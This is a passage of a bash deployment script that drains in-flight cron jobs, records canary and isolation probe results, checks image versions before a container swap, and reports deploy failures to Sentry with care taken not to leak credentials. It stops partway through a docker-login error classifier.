# all as `claude` children INSIDE the prod container — so detection must match
# ANY in-container claude child, NOT an Inngest-pool-scoped runs query (which
# would miss agent-runtime children and let the stop kill them). `docker exec`
# enters the container PID namespace where the child is a descendant of PID 1.
# Wrapped in its own `timeout` so a hung `docker exec` cannot extend the drain
# past the wall-clock (G5). Returns 0 (true) when a claude child is live.
cron_in_flight() {
  timeout "${CRON_DRAIN_PROBE_TIMEOUT}" \
    docker exec soleur-web-platform pgrep -f "claude" >/dev/null 2>&1
}

# report_cron_drain_timeout: loud, no-SSH page for the ONLY path that kills a
# cron. The load-bearing signal is the cron-drain state file (surfaced as
# cron_drain_timed_out=true over /hooks/deploy-status by cat-deploy-state.sh) +
# a journald WARN (→ Better Stack). Sentry is best-effort + env-guarded (mirrors
# container-restart-monitor.sh sentry_event). Fail-open: never aborts the deploy
# under `set -e` (callers add `|| true`).
report_cron_drain_timeout() {
  local waited="$1"
  logger -t "$LOG_TAG" "CRON_DRAIN_TIMEOUT: waited ${waited}s, claude still in flight — stopping container (in-flight cron will be killed; retries:1)"
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    local payload
    payload="$(jq -n --arg w "$waited" \
      '{message: ("ci-deploy cron drain timed out after " + $w + "s — in-flight cron killed by container swap"),
        level: "error", platform: "other", logger: "ci-deploy",
        tags: {feature: "ci-deploy", op: "cron-drain-timeout"},
        extra: {cron_drain_wait_secs: ($w | tonumber)}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "CRON_DRAIN: Sentry POST failed (timeout event)"
  fi
}

# write_cron_drain_state: persist the drain outcome for the no-SSH deploy-status
# webhook (cat-deploy-state.sh cron_drain_json reads this; safe sentinels -1 /
# false when the file is absent because a deploy never reached the drain). Always
# returns 0 so a state-write failure never converts into a deploy failure.
write_cron_drain_state() {
  local wait_secs="$1" timed_out="$2" tmp
  tmp="$(mktemp "${CRON_DRAIN_STATE_FILE}.XXXXXX" 2>/dev/null)" || return 0
  printf '{"cron_drain_wait_secs":%d,"cron_drain_timed_out":%s}\n' \
    "$wait_secs" "$timed_out" > "$tmp" 2>/dev/null || { rm -f "$tmp"; return 0; }
  mv "$tmp" "$CRON_DRAIN_STATE_FILE" 2>/dev/null || { rm -f "$tmp"; return 0; }
  return 0
}

# write_sandbox_canary_state: persist the faithful-canary verdict for the no-SSH
# deploy-status surface (#5875 / ADR-079). Always returns 0 — the canary is
# NON-BLOCKING (dark-launch), so a state-write failure must never abort a deploy.
# jq builds the JSON so the reason/sdk_version strings are always escaped.
#
# Accumulates the soak signal on the host (deploy-state is the source of truth),
# so the canary-promotion follow-through is a single stateless GET rather than an
# issue-comment ledger:
#   - `pass`          → increment `consecutive_pass`; pin `first_pass_at` on the
#                       first green (self-pins the soak window strictly after this
#                       deploy — no operator timestamp to hand-pin).
#   - `sandbox_broken`→ reset both to 0 (a faithful FAIL restarts the soak).
#     (reset set is actually $5 reset_re — `sandbox_broken` is just the
#     default for the faithful caller; the #2640 probe passes its
#     own RED classes.)
#   - infra_error/*   → HOLD prior counters (a docker/exec hiccup or the
#                       dark-launch `fixture_uncaptured` state is a non-signal).
# $7 extra (optional): a JSON OBJECT merged into the one atomic write (the SDK Bash smoke's `coverage` and
# `consecutive_infra_error`), so a verdict and the fields that qualify it can never be observed apart. An argument that is not
# a JSON object is ignored (the base record is still written). Internal literal from the call site, never operator input.
# $6 ledger: an identity stamp naming WHICH mechanism's ledger this write
# belongs to (the Sentry-op vocabulary: sandbox-canary / workspace-isolation).
# The readers in cat-deploy-state.sh refuse
# a file whose stamp is present-but-foreign — closing the env-alias blind spot
# where an override points a canary ledger AT another ledger's path and foreign
# `pass` verdicts would otherwise inflate the wrong soak.
write_sandbox_canary_state() {
  # $5 reset_re: an ERE alternation naming this ledger's RED verdict classes
  # (soak-reset). Internal literal from the call sites, never operator input.
  local verdict="$1" reason="$2" sdk_version="${3:-}" state_file="${4:-$SANDBOX_CANARY_STATE_FILE}" reset_re="${5:-sandbox_broken}" ledger="${6:-sandbox-canary}" extra="${7:-}" tmp now prior_pass prior_first
  now="$(date +%s)"
  if [[ -n "$extra" ]] && ! jq -e 'type == "object"' <<<"$extra" >/dev/null 2>&1; then extra=""; fi
  [[ -n "$extra" ]] || extra='{}'
  prior_pass=0; prior_first=0
  if [[ -f "$state_file" ]]; then
    # Foreign-ledger guard: a file carrying another mechanism's `ledger` stamp
    # (an env-alias misconfig interleaving vocabularies) contributes NO prior
    # counters — the soak restarts rather than inheriting foreign greens.
    local prior_ledger
    prior_ledger="$(jq -r '.ledger // ""' "$state_file" 2>/dev/null || echo "")"
    if [[ -z "$prior_ledger" || "$prior_ledger" == "$ledger" ]]; then
      prior_pass="$(jq -r '.consecutive_pass // 0' "$state_file" 2>/dev/null || echo 0)"
      prior_first="$(jq -r '.first_pass_at // 0' "$state_file" 2>/dev/null || echo 0)"
      [[ "$prior_pass" =~ ^[0-9]+$ ]] || prior_pass=0
      [[ "$prior_first" =~ ^[0-9]+$ ]] || prior_first=0
    fi
  fi
  local consecutive_pass first_pass_at
  case "$verdict" in
    pass)
      consecutive_pass=$((prior_pass + 1))
      if [[ "$prior_first" -gt 0 ]]; then first_pass_at="$prior_first"; else first_pass_at="$now"; fi
      ;;
    *)
      if [[ "$verdict" =~ ^($reset_re)$ ]]; then
        consecutive_pass=0; first_pass_at=0
      else
        consecutive_pass="$prior_pass"; first_pass_at="$prior_first"
      fi ;;
  esac
  tmp="$(mktemp "${state_file}.XXXXXX" 2>/dev/null)" || return 0
  jq -nc \
    --arg v "$verdict" --arg r "$reason" --arg s "$sdk_version" --arg l "$ledger" --argjson ts "$now" \
    --argjson cp "$consecutive_pass" --argjson fp "$first_pass_at" --argjson x "$extra" \
    '{verdict:$v, reason:$r, sdk_version:$s, checked_at:$ts, consecutive_pass:$cp, first_pass_at:$fp, ledger:$l} + $x' \
    > "$tmp" 2>/dev/null || { rm -f "$tmp"; return 0; }
  mv "$tmp" "$state_file" 2>/dev/null || { rm -f "$tmp"; return 0; }
  return 0
}

# sandbox_canary_sentry_event: loud, no-SSH page on a faithful-canary FAIL — the
# signal #5873 lacked (hr-no-ssh-fallback-in-runbooks: never journald-only). Best-
# effort + env-guarded, mirrors report_cron_drain_timeout. Fail-open under set -e.
# $5: what happened to the deploy, for a caller that blocked it. Empty = report-only.
sandbox_canary_sentry_event() {
  local verdict="$1" reason="$2" sdk_version="${3:-}" op="${4:-sandbox-canary}" outcome="${5:-}"
  logger -t "$LOG_TAG" "SANDBOX_CANARY_FAIL: verdict=$verdict reason=$reason sdk=$sdk_version (op=$op; ${outcome:-report-only canary, never gated})"
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    local payload
    payload="$(jq -n --arg v "$verdict" --arg r "$reason" --arg s "$sdk_version" --arg o "$op" \
      --arg d "${outcome:-report-only canary; deploy NOT rolled back}" \
      '{message: (($o | sub("^sandbox-canary"; "sandbox canary"; "i")) + " " + $v + " (" + $r + ")" + (if ($s | length) > 0 then " — SDK " + $s else "" end) + " — " + $d),
        level: "error", platform: "other", logger: "ci-deploy",
        tags: {feature: "agent-sandbox", op: $o, verdict: $v},
        extra: {reason: $r, sdk_version: $s}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "SANDBOX_CANARY: Sentry POST failed"
  fi
}

# write_workspace_isolation_state: persist the workspace-isolation probe verdict
# for the no-SSH deploy-status surface (#2640) — a thin wrapper over
# write_sandbox_canary_state (#5875 / ADR-079), which is already parameterized
# by state file. Deltas: no sdk_version (a vitest run carries none) and a
# different reset set — `workspace_isolation_failed`/`workspace_isolation_timeout`
# are this probe's RED classes (its `sandbox_broken` equivalent). Always
# returns 0: NON-BLOCKING dark-launch (wg-dark-launch-deploy-gates), so a
# state-write failure must never abort a deploy.
write_workspace_isolation_state() {
  write_sandbox_canary_state "$1" "$2" "" "$WORKSPACE_ISOLATION_STATE_FILE" \
    'workspace_isolation_failed|workspace_isolation_timeout' 'workspace-isolation'
}

# write_sdk_bash_smoke_state <verdict> <reason> <extra-json>: the SDK Bash smoke's ledger write (#10453), a thin wrapper over
# write_sandbox_canary_state like write_workspace_isolation_state above. Its RED class is sdk_bash_smoke_failed (resets the
# soak); smoke_infra_error HOLDS the counters. The ledger stamp is SDK_BASH_SMOKE_LEDGER_STAMP, the only spelling in this file.
# Always returns 0 (NON-BLOCKING): the caller reads the ledger back to learn whether the write landed.
write_sdk_bash_smoke_state() {
  write_sandbox_canary_state "$1" "$2" "" "$SDK_BASH_SMOKE_STATE_FILE" 'sdk_bash_smoke_failed' "$SDK_BASH_SMOKE_LEDGER_STAMP" "${3:-}"
}

# workspace_isolation_sentry_event: loud, no-SSH page on a RED isolation verdict
# (#2640) — fires ONLY on workspace_isolation_failed / workspace_isolation_timeout,
# NEVER on canary_infra_error (expected while pre-tooling canary images still
# deploy) or pass. Emits its own WORKSPACE_ISOLATION_FAIL marker (the runbook
# keys on it) and delegates the payload to sandbox_canary_sentry_event with
# op=workspace-isolation. Best-effort + env-guarded. Fail-open under set -e.
workspace_isolation_sentry_event() {
  local verdict="$1" reason="$2"
  logger -t "$LOG_TAG" "WORKSPACE_ISOLATION_FAIL: verdict=$verdict reason=$reason (report-only canary probe; deploy NOT rolled back)" || true
  sandbox_canary_sentry_event "$verdict" "$reason" "" "workspace-isolation" || true
}

# cosign_verify_event: loud, no-SSH page on an image-signature verify failure
# (#5933 Item 4). Best-effort + env-guarded, mirrors sandbox_canary_sentry_event.
# The `verify_result` tag discriminates ALL failure modes in one event so the
# root cause is decided without SSH. Fail-open under set -e.
cosign_verify_event() {
  local result="$1" ref="$2" detail="${3:-}"
  logger -t "$LOG_TAG" "IMAGE_VERIFY_FAIL: result=$result ref=$ref mode=$IMAGE_VERIFY_MODE detail=$detail"
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    local payload
    payload="$(jq -n --arg r "$result" --arg ref "$ref" --arg d "$detail" --arg m "$IMAGE_VERIFY_MODE" \
      '{message: ("image signature verify " + $r + " (" + $ref + ")"),
        level: (if $m == "enforce" then "error" else "warning" end),
        platform: "other", logger: "ci-deploy",
        tags: {feature: "supply-chain", op: "image-verify", verify_result: $r, mode: $m},
        extra: {ref: $ref, detail: $d}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "IMAGE_VERIFY: Sentry POST failed"
  fi
}

# image_freshness_event <result> <ref> <expected> <actual> <detail>: loud, no-SSH page when the
# pre-swap freshness check aborts a web deploy (#6428). Every result it is called with ABORTS the
# deploy, so every event is level=error; `freshness_result` discriminates the cause in one event:
#   version_mismatch — the image was built as another version (the stale-but-signed zot image);
#   version_absent   — the image carries no usable BUILD_VERSION (missing, empty or `dev`);
#   version_ambiguous — the image config carries more than one BUILD_VERSION entry;
#   inspect_failed   — `docker inspect` of the ref about to be run failed.
# <actual> comes from the image config, so it is DISPLAYED only through _freshness_display (a
# bounded, printable shape) — a control character or an oversized value never reaches journald
# or the Sentry payload, and cannot E2BIG the logger/jq argv and silence the page.
# Paged by sentry_alert.image_freshness_mismatch (issue-alerts.tf, op == image-freshness). Tagged
# host_id so the host is attributable from Sentry alone. Best-effort + env-guarded, mirrors
# cosign_verify_event. Fail-open under set -e.
_freshness_display() {
  if [[ "${1:-}" =~ ^[0-9A-Za-z.+-]{1,64}$ ]]; then printf '%s' "$1"; else printf '<invalid:len=%d>' "${#1}"; fi
}

image_freshness_event() {
  local result="$1" ref="$2" expected="$3" actual detail="${5:-}"
  actual="$( [[ -z "${4:-}" ]] || _freshness_display "$4" )"
  logger -t "$LOG_TAG" "IMAGE_FRESHNESS_FAIL: result=$result ref=$ref expected=$expected actual=${actual:-<none>} detail=$detail"
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    local payload
    payload="$(jq -n --arg r "$result" --arg ref "$ref" --arg e "$expected" --arg a "$actual" \
      --arg d "$detail" --arg h "${HOST_ID:-}" \
      '{message: ("image freshness " + $r + ": deploy of " + $e + " refused, image is " + (if $a == "" then "<no BUILD_VERSION>" else $a end)),
        level: "error", platform: "other", logger: "ci-deploy",
        tags: {feature: "supply-chain", op: "image-freshness", freshness_result: $r, host_id: $h},
        extra: {ref: $ref, expected: $e, actual: $a, detail: $d}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "IMAGE_FRESHNESS: Sentry POST failed"
  fi
}

# verify_image_freshness <ref> <tag>: the pre-swap freshness gate (#6428). A zot that serves an OLD
# but validly signed image for the requested tag passes verify_image_signature — the old image IS
# validly signed — and before this check nothing noticed until the release workflow's post-deploy
# /health version check, after the stale container was already serving (and never on web-2, which
# serves no ingress). The release build bakes `ENV BUILD_VERSION=<next>` into the image it tags
# `v<next>` (reusable-release.yml → apps/web-platform/Dockerfile), and every deploy caller sends
# `v<BUILD_VERSION>`, so `BUILD_VERSION == ${tag#v}` holds for every correctly served image: a
# release, a rollback to an older release, a seccomp same-version reload, a local-cache rescue.
#
# <ref> is VERIFIED_REF — the ref the canary and production run next — never "$IMAGE:$TAG", which
# can be re-pointed after the verify. The value comes from the image's own config, so it is bound
# to those bytes; it is covered by the cosign signature only when the verify passed (WARN mode also
# runs an unverified digest, and the tag on inspect_failed).
#
# FAILS CLOSED: returns 1 (caller aborts, the OLD container stays live) on a mismatch AND whenever
# the version cannot be established (inspect failure, no BUILD_VERSION line, empty, or `dev`), and
# sets the global FRESHNESS_ABORT_REASON to the deploy-state reason: `image_stale_version` for a
# mismatch, `image_version_unverifiable` otherwise (incl. a config with two BUILD_VERSION entries,
# where the value the process sees is not decidable from here). Every
# image zot can serve for a v-tag has carried BUILD_VERSION since 2026-03, so the closed arm costs
# no legitimate deploy. Emits `IMAGE_FRESHNESS: ok …` on success — the Better Stack liveness marker
# showing a host actually ran the check (a host still on an older ci-deploy.sh, e.g. web-2 until its
# next replace per #9151, emits none). The comparison is exact string equality on the WHOLE key.
verify_image_freshness() {
  local ref="$1" tag="$2" expected="${2#v}" env_out="" rc=0 actual="" count=0 line
  FRESHNESS_ABORT_REASON="image_version_unverifiable"
  # Capture first, THEN parse: a `done < <(docker inspect …)` loop would lose the exit code, and a
  # failed inspect would read as "no BUILD_VERSION line". `200>&-` closes the FD-200 deploy lock
  # for this child (#5062). `--type image`: a container sharing the ref's name would otherwise win,
  # and its Config.Env carries runtime -e/--env-file values, not what the image was built as.
  env_out="$(docker inspect --type image --format '{{range .Config.Env}}{{println .}}{{end}}' "$ref" 2>/dev/null 200>&-)" || rc=$?
  if [[ "$rc" -ne 0 ]]; then
    image_freshness_event "inspect_failed" "$ref" "$expected" "" "docker inspect rc=$rc"
    return 1
  fi
  while IFS= read -r line; do
    if [[ "$line" == BUILD_VERSION=* ]]; then
      actual="${line#BUILD_VERSION=}"; count=$((count + 1))
    fi
  done <<< "$env_out"
  if [[ "$count" -gt 1 ]]; then
    image_freshness_event "version_ambiguous" "$ref" "$expected" "" "the image config carries $count BUILD_VERSION entries"
    return 1
  fi
  if [[ -z "$actual" || "$actual" == "dev" ]]; then
    image_freshness_event "version_absent" "$ref" "$expected" "$actual" "the image carries no released BUILD_VERSION, so its version cannot be checked against $tag"
    return 1
  fi
  if [[ "$actual" != "$expected" ]]; then
    FRESHNESS_ABORT_REASON="image_stale_version"
    image_freshness_event "version_mismatch" "$ref" "$expected" "$actual" "the registry served an image built as another version for $tag (stale-but-signed)"
    return 1
  fi
  FRESHNESS_ABORT_REASON=""
  logger -t "$LOG_TAG" "IMAGE_FRESHNESS: ok ref=$ref expected=$expected actual=$actual"
  return 0
}

# _pull_result_is_auth_denied <stderr-content>: the SINGLE source of truth for
# "is this docker pull stderr a credential-capability denial?" (#6400). Both
# pull_failure_event's classifier AND — until #8036 1c retired it — the pull-site auth-recovery
# gate called this predicate so they agreed BY CONSTRUCTION. The recovery gate is gone; the
# classifier still uses it, so an auth-shaped zot failure is still LABELLED as one on the way out.
# Keep it single-sourced rather than inlining the regex at the one surviving caller — a
# second copy of the regex would drift (cq/paren-safety class). It classifies the
# stderr CONTENT passed as $1, never a file path: the caller must pass
# `tail -c 400 "$perr"`, not "$perr", or the match silently no-ops (security/P2-E).
_pull_result_is_auth_denied() {
  printf '%s' "${1:-}" | grep -ciE 'unauthorized|authentication required|denied|forbidden' >/dev/null
}

# _pull_result_is_transient <stderr-content>: the SINGLE source of truth for "is this docker
# pull stderr a TRANSIENT/network failure that a warm retry can absorb?" (#6525). Same anti-drift
# contract as _pull_result_is_auth_denied: BOTH pull_failure_event's `network` classifier arm AND
# the pull-site retry gate (_pull_with_transient_retry, #8036 1c — was _ghcr_pull_or_recover)
# call this predicate, so they agree BY
# CONSTRUCTION — a second inline copy of the regex would drift. Classifies the stderr CONTENT ($1),
# never a file path. The token set is verified NON-OVERLAPPING with the auth-denied class handled by
# _pull_result_is_auth_denied above AND with the manifest-unknown/not-found class handled by
# pull_failure_event's manifest arm: note the transient `no such host` shares a `no such` prefix
# with the manifest `no such manifest`, so this anchors on the full host token and precedence stays
# auth then manifest then transient in pull_failure_event. `timeout` subsumes i/o timeout / TLS
# handshake timeout / connection timeout; case-insensitive word-boundary EOF subsumes `unexpected
# EOF`. Deepen docker-stderr research adds the canonical Go timeout (deadline-exceeded), the
# registry-5xx unexpected-status shape, the net/http client cancel-while-waiting shape, and the
# DNS-resolver misbehaving shape.
_pull_result_is_transient() {
  printf '%s' "${1:-}" | grep -ciE 'context deadline exceeded|timeout|timed out|temporary failure|no route|connection refused|connection reset|network is unreachable|no such host|server misbehaving|request canceled while waiting|received unexpected http status: 5|\bEOF\b' >/dev/null
}

# pull_failure_event: loud, no-SSH page on an authenticated PRIVATE-pull denial
# (#6005). Every deploy + fresh boot now hard-depends on a valid GHCR credential
# (M2 SPOF), so a pull auth failure must be Sentry/Better-Stack-diagnosable, not
# journald-only (hr-no-ssh-fallback-in-runbooks). The raw docker stderr is SCRUBBED
# to a coarse classification BEFORE it enters the payload — a 401/403 daemon error
# can echo the registry Authorization header (security-sentinel #7). Fail-open.
# #6400: optional 3rd arg recovery_stage — on an auth-denied MISS the pull-site
# caller passes refetch_unavailable|relogin_failed|pull_still_denied so ONE event
# discriminates the root-cause branch (no second event on the miss path). The tag is
# an empty string on a non-auth failure — grouping is unchanged (op/pull_result
# identical to pre-#6400; Sentry fingerprinting is message/culprit-based, not tag-based).
pull_failure_event() {
  local ref="$1" detail_raw="${2:-}" recovery_stage="${3:-}" pull_result
  if   _pull_result_is_auth_denied "$detail_raw"; then pull_result="auth_denied"
  elif printf '%s' "$detail_raw" | grep -ciE 'manifest unknown|not found|no such manifest' >/dev/null; then pull_result="manifest_unknown"
  elif _pull_result_is_transient "$detail_raw"; then pull_result="network"   # #6525: shared predicate (was a narrower inline regex); precedence stays auth → manifest → transient. Tag value `network` UNCHANGED (Sentry grouping / zot_mirror_fallback_rate key on it). Widens the `network` set vs pre-#6525 — see the recovery gate + reclassification-safety check.
  else pull_result="pull_failed"
  fi
  # `zot_gate_status` is EMITTED, not merely used to classify. The detail string is consumed by
  # the three classifiers above and then discarded — it reaches no sink — so interpolating the
  # gate status into it repaid nothing. An operator opening this event needs to get from
  # "image pull failed" to WHY zot was not available without an SSH session; this tag plus the
  # matching ZOT_GATE_DEGRADED line is that path (hr-no-ssh-fallback-in-runbooks).
  logger -t "$LOG_TAG" "IMAGE_PULL_FAIL: ref=$ref result=$pull_result recovery_stage=${recovery_stage:-none} zot_gate_status=${ZOT_GATE_STATUS:-unknown}"
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    local payload
    # #6396: tag host_id so a deploy-path pull failure is host-attributable from Sentry alone
    # (PR #6395 had to cross-reference the release aggregate JSON to pin it to web-2). The
    # readonly HOST_ID global (:137-157) is empty-safe; jq emits an empty-string tag if unset.
    # #6400: recovery_stage tag surfaces the recovery branch on an auth-denied miss.
    payload="$(jq -n --arg ref "$ref" --arg r "$pull_result" --arg h "${HOST_ID:-}" --arg rs "$recovery_stage" \
      --arg gs "${ZOT_GATE_STATUS:-unknown}" \
      '{message: ("image pull failed (" + $r + ") " + $ref),
        level: "error", platform: "other", logger: "ci-deploy",
        tags: {feature: "supply-chain", op: "image-pull", pull_result: $r, host_id: $h,
               recovery_stage: $rs, zot_gate_status: $gs},
        extra: {ref: $ref}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "IMAGE_PULL: Sentry POST failed"
  fi
}

# pull_auth_recovery_event <ref> <stage>: fail-open, env-guarded Sentry breadcrumb
# fired ONLY on a recovered-success at the GHCR pull site (#6400). Distinct
# op:image-pull-recovery + level:info keeps recovered-successes OUT of the
# WEB-PLATFORM-59 (op:image-pull, error) failure grouping — the recovery firing at
# all IS the signal the baked cred was login-ok/pull-deny. host_id-tagged (#6396).
# NEVER includes raw docker stderr; payload built with jq -n --arg. Same store
# transport as pull_failure_event.
pull_auth_recovery_event() {
  local ref="$1" stage="${2:-recovered}"
  logger -t "$LOG_TAG" "IMAGE_PULL_RECOVERED: ref=$ref stage=$stage"
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    local payload
    payload="$(jq -n --arg ref "$ref" --arg s "$stage" --arg h "${HOST_ID:-}" \
      '{message: ("image pull recovered (" + $s + ") " + $ref),
        level: "info", platform: "other", logger: "ci-deploy",
        tags: {feature: "supply-chain", op: "image-pull-recovery", recovery_stage: $s, host_id: $h},
        extra: {ref: $ref}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "IMAGE_PULL_RECOVERY: Sentry POST failed"
  fi
}

# registry_pull_event <registry> <image_kind> <tag>: success breadcrumb recording
# WHICH registry served a pull (#6122/ADR-096). registry ∈ {zot, local-cache}; image_kind ∈
# {web, inngest}. `ghcr-fallback` was a third value until #8036 1c deleted its only emit site;
# it is not accepted here any more, and zot-soak-6122.sh's matching FAIL_QUERIES entry went with
# it. Do NOT reintroduce the spelling without an alarm condition to match — it would emit at
# level=warning into a rule that no longer has a filter for it, i.e. silently.
# local-cache (#6512) is the last-resort same-version reload rescue — since 1c that means the
# SOLE registry failed to serve an already-running image, a strictly worse condition than the
# two-registry outage this comment used to describe — so it is level=warning, watched by the
# DEDICATED local_cache_reload_rate issue-alert (NOT the zot soak). Emitted ONLY when zot was ACTUALLY attempted (ZOT_ACTIVE=1);
# a deploy whose gate left ZOT_ACTIVE=0 emits no success breadcrumb (zot has been live since the
# 2026-07-17 cutover, so that is an outage, not a dark launch; when zot is configured the gate
# reports it via zot_gate_degraded_event). Fail-open, same Sentry store transport as pull_failure_event.
registry_pull_event() {
  local registry="$1" image_kind="$2" tag="$3"
  logger -t "$LOG_TAG" "IMAGE_PULL_OK: registry=$registry image=$image_kind tag=$tag"
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    local payload
    payload="$(jq -n --arg reg "$registry" --arg img "$image_kind" --arg t "$tag" \
      '{message: ("image pulled from " + $reg + " (" + $img + ":" + $t + ")"),
        level: (if $reg == "local-cache" then "warning" else "info" end),
        platform: "other", logger: "ci-deploy",
        tags: {feature: "supply-chain", op: "image-pull", registry: $reg, image: $img},
        extra: {tag: $t}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "IMAGE_PULL: Sentry POST failed"
  fi
}

# ============================ #6497 docker-login diagnostics ============================
# The gate could not name its own failure: every deploy since 08:27Z emitted
# `class=unclassified http=none`, and `unclassified` was MEASURED to hold >=4 distinct modes
# (helper-missing / empty-stderr / disk-full / non-TTY), so observing it discriminated almost
# nothing. The block below buys the datum. It does NOT attempt the repair — the cause is not
# yet known and a guess ships to every web host.
#
# THE SECURITY PROPERTY, stated as the thing that is actually true (not as "the allow-list is
# closed", which is a weaker claim that a future edit can silently break):
#
#     NO PARAMETER EXPANSION APPEARS IN ANY `printf` ARGUMENT IN THE EMITTER.
#
# `_login_kw` and `_login_tok` are THE EMITTER: they are the only functions that receive the
# raw stderr, and every `printf` in them takes a HARDCODED LITERAL. They are therefore
# structurally incapable of echoing their input — not "filtered", incapable. That property is
# grep-checkable (`ci-deploy.test.sh` › T-5B-15, which greps these bodies for a printf taking a
# parameter expansion and requires zero; T-5B-14 covers it behaviourally through the
# unclassified path, and T-5B-16 fuzzes 219 inputs against the closed set). It survives a regex
# defect, and survives future loosening of the patterns. This is Form B; Form A (a regex FILTER that re-emits `$t` when it
# matches) has the SAME output set but the opposite failure mode: Form A degrades to
# DISCLOSURE, Form B degrades to a wrong label. Do not "simplify" these into a filter.
#
# Why this matters here specifically: ZOT_PULL_USER / GHCR_READ_USER are the founder's own
# credentials, `docker login` stderr can echo a username, and BOTH sinks leave the box (Sentry,
# and journald -> Vector -> Better Stack UNSCRUBBED). A leaked GHCR read credential is also a
# supply-chain path to every end user of the web platform.

# _login_kw <stderr-content> (#6497): EMITTER. Which of a fixed keyword set matched, as
# comma-terminated HARDCODED tokens. Input never reaches the value.
#
# `case` rather than `grep -q` on purpose, and it is a strict improvement on the plan's own
# prescription: (a) no subprocess, so a probe's normal NON-MATCH cannot return 1 and abort the
# script under `set -e` — the DOMINANT abort class this instrument had to survive, designed out
# at the root rather than contained; (b) no `printf '%s' "$e" |` feed, so the emitter body holds
# no parameter expansion in a printf argument at all.
#
# Every literal below carries an EXPLICIT class — MEASURED, INFERRED, or FALSIFIED. Do not
# collapse them back into a universal ("every literal below is measured except the last N"): the
# #6565 errno round added six INFERRED literals in the middle, and a universal quantifier plus a
# positional carve-out silently became FALSE for them the moment they landed. A comment that
# claims more measurement than was done is exactly the false-measured-comment this instrument
# exists to drain (see `stderr_chars`'s "Do NOT restate 40 for GHCR" note below, same discipline).
#
#   MEASURED  — observed out of a real `docker login` (docker 29.4.3, live registry:2, Phase 0).
#   INFERRED  — the string is measured (Go 1.21.6 `syscall.Errno.Error()`, exact), but that this
#               errno is the one PRODUCTION hits is NOT measured. That is the open question.
#   FALSIFIED — proposed by a task brief, measurement said no. Kept deliberately.
#
# An unmeasured token is CHEAP in the hatch and EXPENSIVE in a classifier arm — in the hatch it
# simply never matches and the other fields still land; in an arm it mis-routes the operator. `kw`
# is exactly how we learn whether they were ever right. This is only SAFE under Form B: under
# Form A a never-matching probe invites the loosening that leaks.
_login_kw() {
  # --- MEASURED: splits the `cred_store` arm, which would otherwise be a >=2-mode bucket ---
  case "${1:-}" in *'no space left on device'*)   printf 'nospace,' ;; esac          # H-C disk-full
  case "${1:-}" in *'executable file not found'*) printf 'execnotfound,' ;; esac     # H-A helper missing
  case "${1:-}" in *'docker-credential'*)         printf 'credhelper,' ;; esac       # H-A helper family
  case "${1:-}" in *'permission denied'*)         printf 'permdenied,' ;; esac       # EACCES re-check
